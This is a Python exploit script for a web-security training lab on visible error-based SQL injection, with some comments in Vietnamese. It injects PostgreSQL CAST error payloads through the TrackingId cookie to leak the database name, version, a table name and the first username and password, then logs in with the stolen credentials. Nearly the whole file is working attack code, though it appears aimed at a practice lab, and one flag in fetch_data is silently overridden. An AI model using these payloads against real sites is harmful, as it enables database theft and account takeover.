# python sql_injection_solution_13.py -t https://0acb001904bc9df1808ed067000100d3.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3
import string
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class SQLInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()
        self.original_tracking_id = ''
        self.original_session = ''
        self.domain = ''
        self.string_data = []
        # Retry tự động ở tầng urllib3 (KHÔNG sleep giữa các request)
        retry = Retry(
            total=3,
            backoff_factor=0.3,          # chỉ backoff KHI LỖI, không phải mọi request
            status_forcelist=[500, 502, 503, 504],
            allowed_methods=["*"]
        )
        adapter = HTTPAdapter(
            pool_connections=100,
            pool_maxsize=100,
            max_retries=retry
        )
        self.session.mount('http://', adapter)
        self.session.mount('https://', adapter)

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None

    def fetch_url(self):
        url = self.url + "/"
        self.session.get(url=url)

        self.original_tracking_id = self.session.cookies['TrackingId']
        self.original_session = self.session.cookies['session']
        self.domain = self.session.cookies.list_domains()[0] if self.session.cookies.list_domains() else None
        
        print(f"[*] Original TrackingId: {self.original_tracking_id} and session: {self.original_session}")
        print(f"[!] DEBUG: {self.domain}")

    def fetch_data(self, query, option=False):
        url = self.url + "/"
        if option:
            payload = f"{self.original_tracking_id}{query}"
        payload = f"{query}"
        print(f"[!] DEBUG: {payload}")
        # Ghi đè trực tiếp vào session cookies
        self.session.cookies.set('TrackingId', payload, domain=self.domain)
        self.session.cookies.set('session', self.original_session, domain=self.domain)
        
        res = self.session.get(url=url)
        match = re.findall(r"(?<=integer:\s\").*(?=\"</p>)", res.text)
        return match[0]


    def login(self, username, password):
        # Clear tất cả cookie cũ
        self.session.cookies.clear()
        
        login_url = f"{self.url}/login"
        print(f"\n[*] Step 1: fetch url: {login_url} to get csrf token.")

        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        if not csrf_token:
            print("[-] ERROR: Cannot found CSRF Token in Login page.")
            return False

        print(f"[*] Login with username: {username} and password: {password}")
        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        res_post = self.session.post(login_url, data=data)
        if "Log out" in res_post.text or "My account" in res_post.text:
            print("[+] Login successfully!")
            return True

        print("[-] Login failed!")
        return False


def main():
    parser = argparse.ArgumentParser(description="Lab: Visible error-based SQL injection")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = SQLInjectionExploit(args.target, args.proxy)
    exploit_bot.fetch_url()
    print(f"\n[*] Results exploit")
    database_name = exploit_bot.fetch_data(query="' AND 1=CAST((current_database()) AS int)--")
    print(f"[*] Database name: {database_name}")

    database_version = exploit_bot.fetch_data(query="' AND 1=CAST((version()) AS int)--")
    print(f"[*] Database version: {database_version}")

    table_name_limit_1 = exploit_bot.fetch_data(query="'AND 1=CAST((SELECT relname FROM pg_class LIMIT 1)AS int)--", option=True)
    print(f"[*] Table name limit 1: {table_name_limit_1}")

    username_limit_1 = exploit_bot.fetch_data(query="'AND 1=CAST((SELECT username FROM users LIMIT 1)AS int)--", option=True)
    print(f"[*] Username limit 1: {username_limit_1}")

    password_limit_1 = exploit_bot.fetch_data(query="'AND 1=CAST((SELECT password FROM users LIMIT 1)AS int)--", option=True)
    print(f"[*] Password limit 1: {password_limit_1}")

    username = username_limit_1
    password = password_limit_1
    exploit_bot.login(username=username, password=password)

if __name__ == "__main__":
    main()
